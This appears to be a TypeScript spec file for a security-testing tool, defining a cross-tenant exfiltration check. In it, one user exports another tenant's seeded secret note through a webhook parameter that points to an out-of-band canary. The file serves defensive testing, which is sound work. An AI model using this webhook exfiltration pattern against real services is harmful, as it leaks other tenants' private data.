/** The `egress_exfil` route spec (auto-discovered; `oracle-spec-registry.ts` compiles it at its `menuRank`). */
import type { RouteRow } from '../oracle-spec-row-helpers.ts'
import type { RouteCanSettle } from '../oracle-module-contract.ts'

export const spec: RouteRow = {
  isolation: { kind: 'token_unique' },
  nonAuthz: false,
  menuRank: 170,
  personas: 'cross_tenant',
  route: ['egress_exfil', 'egress_exfil', 'cross_tenant_exfiltration'],
  summary:
    "a's request makes the target send b's seeded secret to a's out-of-band canary; a silent twin does not.",
  modes: [
    {
      spec: 'egress_exfil_webhook egress_exfil | victimCanary oobCanary | victimSetup > control > probe',
      ex: `const s = await kovo.http(b.id, 'POST /fixture-a/notes', { json: { body: kovo.mint('victimCanary') } })
kovo.bind({ victimSetup: s })
const own = await kovo.http(a.id, 'POST /fixture-a/notes', { json: { body: 'own note' } })
const exportNote = async r =>
  kovo.http(a.id, 'POST /fixture-a/export', { json: { noteId: (await r.json()).id, webhook: kovo.mint('oobCanary') } })
kovo.bind({ control: await exportNote(own) })
kovo.bind({ probe: await exportNote(s) })`,
    },
  ],
}

/**
 * Universal `kovo-run --prove` candidate: Never a universal candidate: it shares the OOB carrier with `oob_custody`
 * (`--prove egress_exfil`).
 */
export const canSettle: RouteCanSettle = () => false
